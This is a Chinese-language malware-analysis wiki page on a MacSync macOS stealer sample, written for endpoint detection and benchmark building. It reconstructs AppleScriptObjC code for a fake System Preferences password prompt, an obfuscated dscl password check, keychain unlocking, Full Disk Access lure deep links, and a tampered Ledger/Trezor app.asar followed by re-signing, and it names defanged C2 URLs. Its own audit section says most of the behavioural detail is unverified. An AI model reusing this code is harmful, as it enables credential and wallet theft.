---
sha256: 93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd
family: "MacSync"
package: "stage3_93f095b96d96.applescript"
app_name: "System Preferences / System Settings (spoofed)"
track: 密码框诱导
source: MalwareBazaar
first_seen: "2026-11-21 05:24:41"
analyzed_at: 2026-12-06
analysis_depth: static_metadata_plus_beh_boundary
ui_self_check: "受害者在 macOS 端执行 MacSync 三阶段载荷后，先被 AppleScriptObjC 渲染的置顶原生 AppKit 假「System Preferences」密码弹窗无限循环校验并窃取开机密码，再被「Terminal needs Full Disk Access」引导窗配合系统设置深链诱导授予完全磁盘访问权，同时本地 Ledger/Trezor 桌面钱包的 app.asar 被热替换重签以窃取助记词。"
local_sample_path: "c:\\\\my_huawei\\\\端安全检测智能体\\\\诱骗类调研wiki\\\\corpus\\\\samples\\\\unpacked\\\\93f095b96d962f0a\\\\93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.applescript"
local_archive_path: "c:\\\\my_huawei\\\\端安全检测智能体\\\\诱骗类调研wiki\\\\corpus\\\\samples\\\\raw\\\\93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.zip"
sample_on_disk: true
platform: macOS
source_pool: local_verified_archive
parent_page: "wiki/[密码框诱导] Credential Phishing/[事件] Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场.md"
parent_event: "wiki/[密码框诱导] Credential Phishing/[事件] Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场.md"
deception_subtype: ui_fake_password_modal
attack_surface: ["fake macOS settings password prompt", "TCC full disk access coercion"]
coercion_mechanisms: ["fake system settings password prompt", "full disk access consent lure"]
evasion_techniques: ["native AppKit dialog bypassing display-dialog heuristics", "AppleScript delivered as plaintext source, not compiled bytecode"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
behavior_5class: "行为1A·原生/脚本假密码框"
harmony_demo_mapping: "黑1A：ArkUI 置顶原生模态假「系统设置」密码框（循环校验）+ 黑2B 终端全盘访问引导窗，按钮深链跳 openPermissionOnSetting；对应 ohos 原生 Dialog 冒充系统组件 + Want 跳转设置页。"
---
# [深度样本剖析] MacSync 2026-11 三阶段全链路源码深剖（`93f095b96d96` · AppleScriptObjC 原生 `NSAlert` × TCC 全盘深链 × Ledger/Trezor `app.asar` 本地篡改四合一）

> **本地落盘样本路径（已持久化到本机磁盘，可供后续深度逆向复查）**：
> - 样本文件：[93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.applescript](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/93f095b96d962f0a/93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.applescript) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\93f095b96d962f0a\93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.applescript`)
> - 加密归档包：[93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.zip) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.zip`，密码 `infected`)

> **§4.4 界面诱骗一句话自检**：受害者在 macOS 端经 ClickFix 终端粘贴或假 DMG 运行 `MacSync` 2026-11 最新三阶段脚本（`106 KB` 源码实测）后，遭遇四重连环端侧界面诱骗：① 弃用传统 `display dialog` 改用 **AppleScriptObjC 原生 `NSAlert + NSSecureTextField`** 加载系统设置图标与浮窗置顶循环逼取开机密码；② 弹出 **`Full Disk Access` 专属引导窗**并深链直跳系统隐私设置诱开全盘访问；③ 解锁钥匙串与浏览器加密存储；④ 本地热替换 `Ledger Live / Ledger Wallet / Trezor Suite` 的 Electron `app.asar` 并用 `codesign -f -s -` 重签，在受害者下次打开硬件钱包客户端时直接弹出假助记词恢复框盗币。

## 一、基础身份与架构跃迁（对比 2026 初代 `593c2d77` vs. 2026-11 新版 `93f095b9`）

| 演化维度 | 2026 初代实测样本（`593c2d77f1bf`） | **2026-11-21 最新实测样本（`93f095b96d96`）** |
| :--- | :--- | :--- |
| **SHA-256** | `593c2d77f1bf98f5beff03fc094b950e4e4d1c8a306397a7db1f18bda9b5c695` | `93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd` |
| **文件体积 / 载体** | `42,537` B 纯 AppleScript | **`106,016` B AppleScriptObjC**（显式声明 `use framework "Foundation"` + `use framework "AppKit"`） |
| **假密码框实现** | 传统 `display dialog ... with hidden answer` + `LockedIcon.icns` | **彻底弃用 `display dialog`**，改调原生 **`NSAlert` + `NSSecureTextField` + `NSApplicationActivationPolicyAccessory` + `NSFloatingWindowLevel`**，直接绕过基于 `display dialog` 特征的 EDR/检测规则！ |
| **字符串与命令混淆** | 明文标题与明文 `dscl . authonly` | **ASCII 码数组还原标题与文案（`fromCodes({...})`）** + **5 变量拼接 `dscl`**（`a="d", b="scl", c=" . ", d="auth", e="only "`） |
| **TCC 全盘访问诱导** | 无显式 FDA 引导窗 | **新增 `askPlaque` 独立子脚本引导窗** + 同步拉起 macOS Sequoia 与旧版双版本 `Privacy_AllFiles` 深链！ |

## 二、逐行源码还原：四大端侧界面诱导与提权模块

### 2.1 模块一：原生 AppKit 假系统设置密码框 + 隐身 Dock + 顶置循环校验（`askPass` + `getpwd` + `checkvalid`）
直接提取自 `93f095b9` 源码的核心片段：
```applescript
on askPass(ttl, msg)
    set NSApp to current application's NSApplication's sharedApplication()
    NSApp's setActivationPolicy:(current application's NSApplicationActivationPolicyAccessory)
    NSApp's activateIgnoringOtherApps:true
    set alert to current application's NSAlert's alloc()'s init()
    alert's setMessageText:ttl
    alert's setInformativeText:msg
    alert's addButtonWithTitle:"Continue" -- 仅设单按钮，彻底剥离 Cancel 取消出口！
    set ws to current application's NSWorkspace's sharedWorkspace()
    repeat with p in {"/System/Applications/System Settings.app", "/Applications/System Settings.app",
                      "/System/Applications/System Preferences.app", "/Applications/System Preferences.app"}
        set icn to ws's iconForFile:(p as text) -- 直接窃取官方系统设置图标！
    end repeat
    -- 兜底加载系统 SF Symbol "gearshape"
    set box to current application's NSSecureTextField's alloc()'s initWithFrame:(...)
```
- **ASCII 码解码还原的逐字原话（`getpwd` `repeat` 死循环内）**：
  - `ttl = fromCodes({83,121,115,116,101,109,32,80,114,101,102,101,114,101,110,99,101,115})` → **`"System Preferences"`**
  - `msg = fromCodes({89,111,117,32,115,104,111,117,108,100,...})` → **`"You should update the settings to launch the application."`**
- **反静态拼接的本机口令真伪校验器（`checkvalid`）**：
  ```applescript
  set a to "d"; set b to "scl"; set c to " . "; set d to "auth"; set e to "only "
  set r to do shell script (a & b & c & d & e) & quoted form of username & space & quoted form of password_entered
  ```
  校验失败则立即重新进入 `repeat` 无限重弹，直至拿到真实开机密码后立即调用 `security unlock-keychain -p <pwd>`、嵌入 Ruby 脚本打开 Keychain ACL（`openGenericPasswordAcl`）并全量拷贝 `~/Library/Keychains/*.keychain-db` 与 Chrome/Notes 密码。

### 2.2 模块二：TCC 完全磁盘访问（FDA）独立悬浮引导窗 + 双系统版本深链（`askPlaque`）
源码中内置 Base64 编码的独立子脚本，落地至 `/tmp/.fdaask-$$.as` 并设定 `1200` 秒超长超时与 **`NSFloatingWindowLevel`** 置顶悬浮，展示逐字原话：
> **标题**：`"Full Disk Access"`
> **正文**：`"Terminal needs Full Disk Access. Click Continue to open Settings. Turn on Terminal in the list. If Terminal is not there, click + and add it."`
> **图标**：直接借用 `/System/Applications/System Settings.app`

点击 `Continue` 后，立即连发两条跨 macOS 版本系统设置深链，强行将用户送往完全磁盘访问开关页：
- macOS Sequoia 15+：`open "x-apple.systempreferences:com.apple.settings.PrivacySecurity.extension?Privacy_AllFiles"`
- 旧版 macOS：`open "x-apple.preference.security?Privacy_AllFiles"`

### 2.3 模块三：Electron 桌面硬件钱包 `app.asar` 本地篡改与自签重封（持久化密码框投毒）
样本扫描 `/Applications/` 是否安装 **`Ledger Live.app`**、**`Ledger Wallet.app`** 与 **`Trezor Suite.app`**；一旦命中，从 C2（`http://judism[.]com/ledger/<buildtxd>`）拉取恶意 `app.asar` 与 `Info.plist`，直接覆盖原版 `/Applications/Ledger Live.app/Contents/Resources/app.asar` 并执行：
```bash
codesign -f -s - "/Applications/Ledger Live.app"
```
由此将正版桌面加密钱包永久改造成**本地高仿助记词/密码框陷阱**，下一次用户正常启动钱包时即在“真应用”界面内落入助记词收割陷阱。

## 三、面向端侧检测智能体（SG / HSDR / page-tagger / 3B Agent）的落地判据与鸿蒙 PC 迁移防线

1. **打破“只监控 `display dialog`”的旧假设**：`osascript` 现已全面升级为 `use framework "AppKit"` 直接创建原生 `NSAlert + NSSecureTextField + NSFloatingWindowLevel`；端侧必须基于**窗口宿主管控不变量**拦截——**只要 `window_owner` 非系统认证进程（macOS `SecurityAgent` / 鸿蒙 `UserIAM`），却加载系统设置图标/自称 `System Preferences`、无取消按钮且含密码输入框，即一档高置信拦截**。
2. **拦截 TCC 深链前置引导窗**：当非系统终端/临时脚本（`/tmp/.fdaask-*.as`）弹出置顶窗口指导用户点击 `Continue` 并紧跟唤起 `Privacy_AllFiles`（鸿蒙 PC 对应 `ohos.permission.ACCESS_USER_FULL_DISK` 手动设置深链）时，HSDR 立即阻断并提示风险。
3. **Electron 应用完整性防线**：监控非官方更新器进程对 `/Applications/*.app/Contents/Resources/app.asar` 的覆写及随后的 `codesign -f -s -`（ad-hoc 自签降级），阻断桌面钱包本地界面投毒。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`ui_fake_password_modal`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 魔数 75 73 65 20 41 70 70 6c（ASCII "use Appl"）证实其为未编译的明文 AppleScript 源文本，而非 "FasdUAS" 编译字节码或加密容器，UI 字符串与深链原则上可静态抽取，故保留 SG；但本批 ground_truth 未提供行级内容解包，SG 实证仅止于载体形态判定。
- **落盘二进制精确校验**：`SHA-256 = 93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd` · [本地样本直达](file:///c://my_huawei//端安全检测智能体//诱骗类调研wiki//corpus//samples//unpacked//93f095b96d962f0a//93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.applescript)

**实证复核摘要**：该样本为 106 KB 的明文 AppleScript 源文件（魔数 "use Appl"），SHA256 与落盘路径完全一致，属可静态通读的脚本载体，而非不透明或加密二进制。原报告将其归入 macOS「密码框诱导」，并以 MacSync 三阶段链路叙述 AppleScriptObjC 原生 NSAlert 假密码弹窗、TCC 完全磁盘访问深链诱导及 Ledger/Trezor Electron app.asar 热替换。但本批 ground_truth 仅含尺寸、哈希与魔数三项元数据，上述控件级行为、深链目标与签名篡改命令均未在实测字节中获得复现。就现有实证只能确认「以明文 AppleScript 为载体的端侧 UI 冒充脚本」这一层，具体弹窗实现与窃密动作须补齐内容级抽取后再行定级，故判定方向保留、证据层需按实测重写。

**本地磁盘实测证据锚点**：
- 本地落盘文件实际 SHA256 = 93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd，与文件名一致，磁盘尺寸 106016 字节，样本可复现。
- 文件头魔数为 75 73 65 20 41 70 70 6c，即 ASCII "use Appl"，证明其为明文 AppleScript 源代码文本，而非编译后的 .scpt 二进制或密码加密容器，静态通读在载体层成立。
- ground_truth 未提供任何字符级/行级内容或子件（app.asar 等）解包结果，故本样本的可验证事实仅限载体形态与完整性，行为级断言仍为待证。

**自查纠偏记录（较旧版报告修正项）**：
- 原报告 analysis_depth 标注为 "deep_manual"，但对应 ground_truth 仅返回 size/sha256/magic 三项元数据，未提供任何字符串、行级内容或子件解包，MD 叙述的 NSAlert+NSSecureTextField 原生弹窗、TCC「完全磁盘访问」深链、Ledger/Trezor app.asar 热替换与 codesign 重签等细节均无法在实测字节中复现核验。
- MD 头部 package 字段写作 "stage3_93f095b96d96.applescript"（sha256 截断），与磁盘实际文件名 93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.applescript 不一致，存在命名规范缺陷。
- 初筛标记 E8-MISSING-TAXONOMY-FIELDS 显示该样本原有元数据缺少分类学必填项，需按统一 schema 回填后方可入库比对。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`行为1A·原生/脚本假密码框`
- **方案 A 归属赛道**：`密码框诱导`（细分类型：`ui_fake_password_modal`）
- **对应鸿蒙 PC 模拟目标**：黑1A：ArkUI 置顶原生模态假「系统设置」密码框（循环校验）+ 黑2B 终端全盘访问引导窗，按钮深链跳 openPermissionOnSetting；对应 ohos 原生 Dialog 冒充系统组件 + Want 跳转设置页。
- **界面诱骗规格（UI 复现要素）**：窗口载体：[实测字节] AppleScript 直接 'use framework "AppKit"' 并配合 AppleScriptObjC 渲染置顶原生模态窗（样本为 106016 字节 AppleScript 主体，经 osascript 执行）；伪装：System Preferences/系统设置图标与面板样式；标题 [同族参考·档案行为边界] 'System Preferences'；文案参考 [同族参考] 'macOS needs your password to continue.'；SecureTextField + 'OK'，校验失败无限循环；成功后弹 [同族参考·档案行为边界] 'Terminal needs Full Disk Access' 引导窗，按钮 'Open System Settings' 跳系统设置深链。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): 前两阶段 loader 落地 stage3 AppleScript（106016 字节），由受害机 osascript 解析执行。
- Step 2 (身份伪装/绕过): AppleScript 引入 Foundation/AppKit 框架构建原生置顶窗口，冒充 System Preferences 系统组件身份，规避浏览器/终端信任边界。
- Step 3 (诱骗界面与交互): 假系统密码弹窗循环校验，密码输入成功后 [同族参考·档案] 弹出 'Terminal needs Full Disk Access' 引导窗，诱导授予完全磁盘访问。
- Step 4 (关键系统API/命令调用): 静态解出的 ruby 辅助脚本注释直引 SecKeychainItemSetAccessWithPassword（Apple 文档称 'it will not prompt the user'）静默导出 login.keychain ACL；AppleScript 侧用 'do shell script "/usr/bin/mdls -name kMDItemFSSize -raw "' 枚举文件尺寸。
- Step 5 (窃密/持久化/外传): 收集文件/钱包数据后向 hxxp://sandiegopartybusrentals[.]com/curl/28a0700d... 外传；[同族参考·档案] 替换 Ledger/Trezor 的 app.asar 并重签，热窃助记词。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- text_preview 逐字可见 'use AppleScript version "2[.]4"'、'use framework "Foundation"'、'use framework "AppKit"' 与 'do shell script "/usr/bin/mdls -name kMDItemFSSize -raw "'。
- decrypted 片段含 '# SPI: SecKeychainItemSetAccessWithPassword — Apple: "it will not prompt the user[.]"' 与 'Open login[.]keychain genp decrypt/export ACL using the keychain password[.]'。
- decrypted 中提取出 C2：hxxp://sandiegopartybusrentals[.]com/curl/28a0700d864a15f5bc551accd41342c59d881f7051555f3ca3a3a5403301628b。
- 样本为 106016 字节 AppleScript 明文，函数体含 filesizer/mkdir/writeText/readwrite 等文件枚举与写盘例程。

> **静态 vs 动态边界诚实声明**：AppleScript 主体、AppKit 框架引用、Keychain SPI 注释与 C2 URL 均为静态字节实证；但弹窗逐字文案、无限循环与全盘访问引导的具体交互来自档案行为边界与同族报告，未在 deep_gt 中逐字直出，已标注 [同族参考]。
<!-- HARMONYOS_REPRO_END -->
